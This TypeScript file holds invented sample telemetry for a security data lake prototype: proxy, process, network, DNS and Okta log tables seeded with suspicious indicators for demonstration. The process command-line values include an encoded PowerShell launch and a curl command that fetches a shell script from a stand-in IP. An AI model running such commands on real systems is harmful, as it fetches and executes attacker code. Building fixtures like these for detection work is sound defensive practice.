// Sample data for the Security Data Lake prototype. Every name, host, address and
// volume here is invented; addresses come from the documentation ranges.

export type ColType = 'time' | 'text' | 'number';

export interface SdlColumn {
  name: string;
  type: ColType;
  values: readonly (string | number)[];
}

export interface SdlTable {
  name: string;
  integration: string;
  /** Terabytes ingested per day. */
  tbPerDay: number;
  /** Columns in the real table; only a handful are modelled below. */
  totalColumns: number;
  /** Rows per terabyte, for the "Found N rows" line. */
  rowsPerTb: number;
  columns: SdlColumn[];
}

const USERS = ['a.chen', 'm.okafor', 'j.ramirez', 's.patel', 'l.novak', 'd.kim', 'r.haddad', 't.berg'];
const HOSTS = ['FIN-LT-0142', 'ENG-MBP-0388', 'HR-LT-0071', 'SRV-DC-01', 'ENG-LT-0412', 'OPS-WS-0019'];
const SRC_IPS = ['10.20.4.18', '10.20.7.112', '10.20.1.9', '10.31.0.44', '10.20.9.201'];
const DEST_IPS = ['203.0.113.24', '198.51.100.23', '203.0.113.180', '198.51.100.7', '192.0.2.61'];

const T = (name: string): SdlColumn => ({ name, type: 'time', values: [] });

export const TABLES: SdlTable[] = [
  {
    name: 'zscaler_web',
    integration: 'Zscaler Internet Access',
    tbPerDay: 1.4,
    totalColumns: 42,
    rowsPerTb: 820_000_000,
    columns: [
      T('rc_ingested_at'),
      { name: 'user', type: 'text', values: USERS },
      { name: 'url', type: 'text', values: ['login.microsoftonline.com/common/oauth2', 'drive.google.com/file/d/1xQ…', 'pastebin.com/raw/x8Kq2', 'github.com/acme/api/pull/412', 'free-vpn-unblock.net/dl', 'slack.com/api/chat.postMessage'] },
      { name: 'action', type: 'text', values: ['Allowed', 'Allowed', 'Allowed', 'Blocked'] },
      { name: 'url_category', type: 'text', values: ['Business', 'File Sharing', 'Anonymizer', 'Developer Tools', 'Webmail'] },
      { name: 'src_ip', type: 'text', values: SRC_IPS },
    ],
  },
  {
    name: 'process_events',
    integration: 'Endpoint telemetry',
    tbPerDay: 2.6,
    totalColumns: 48,
    rowsPerTb: 1_100_000_000,
    columns: [
      T('rc_ingested_at'),
      { name: 'hostname', type: 'text', values: HOSTS },
      { name: 'process_name', type: 'text', values: ['powershell.exe', 'chrome.exe', 'svchost.exe', 'rundll32.exe', 'python3', 'curl'] },
      { name: 'command_line', type: 'text', values: ['powershell -nop -enc SQBFAFgA…', '"chrome.exe" --type=renderer', 'rundll32.exe shell32.dll,Control_RunDLL', 'curl -s http://198.51.100.23/a.sh', 'svchost.exe -k netsvcs'] },
      { name: 'parent_process', type: 'text', values: ['explorer.exe', 'services.exe', 'winword.exe', 'bash'] },
      { name: 'user', type: 'text', values: USERS },
    ],
  },
  {
    name: 'net_connections',
    integration: 'Endpoint telemetry',
    tbPerDay: 1.9,
    totalColumns: 36,
    rowsPerTb: 1_400_000_000,
    columns: [
      T('rc_ingested_at'),
      { name: 'hostname', type: 'text', values: HOSTS },
      { name: 'dest_ip', type: 'text', values: DEST_IPS },
      { name: 'dest_port', type: 'number', values: [443, 443, 53, 445, 3389, 8443, 22] },
      { name: 'protocol', type: 'text', values: ['TCP', 'TCP', 'UDP'] },
      { name: 'bytes_out', type: 'number', values: [1840, 52_331, 912, 7_204_118, 30_412] },
    ],
  },
  {
    name: 'dns_queries',
    integration: 'Endpoint telemetry',
    tbPerDay: 0.6,
    totalColumns: 18,
    rowsPerTb: 2_600_000_000,
    columns: [
      T('rc_ingested_at'),
      { name: 'hostname', type: 'text', values: HOSTS },
      { name: 'query', type: 'text', values: ['login.microsoftonline.com', 'x7f3k2.duckdns.org', 'update.googleapis.com', 'api.github.com', 'a1b2c3d4e5.top'] },
      { name: 'record_type', type: 'text', values: ['A', 'A', 'AAAA', 'TXT', 'CNAME'] },
      { name: 'response_code', type: 'text', values: ['NOERROR', 'NOERROR', 'NOERROR', 'NXDOMAIN'] },
    ],
  },
  {
    name: 'auth_events',
    integration: 'Okta',
    tbPerDay: 0.12,
    totalColumns: 24,
    rowsPerTb: 1_900_000_000,
    columns: [
      T('rc_ingested_at'),
      { name: 'user', type: 'text', values: USERS },
      { name: 'event_type', type: 'text', values: ['user.session.start', 'user.mfa.challenge', 'user.account.lock', 'policy.evaluate_sign_on'] },
      { name: 'outcome', type: 'text', values: ['SUCCESS', 'SUCCESS', 'FAILURE', 'CHALLENGE'] },
      { name: 'src_ip', type: 'text', values: SRC_IPS },
      { name: 'country', type: 'text', values: ['US', 'US', 'US', 'DE', 'BR', 'NG'] },
    ],
  },
];

export const RANGES = [
  { key: '15m', label: 'Last 15 minutes', days: 1 / 96 },
  { key: '1h', label: 'Last hour', days: 1 / 24 },
  { key: '24h', label: 'Last 24 hours', days: 1 },
  { key: '7d', label: 'Last 7 days', days: 7 },
  { key: '30d', label: 'Last 30 days', days: 30 },
] as const;

export type RangeKey = (typeof RANGES)[number]['key'];

export const DAILY_QUOTA_TB = 12;
export const USED_AT_START_TB = 3.6;

export const DEFAULT_SQL = `SELECT *
FROM zscaler_web
WHERE action = 'Blocked'
LIMIT 100`;
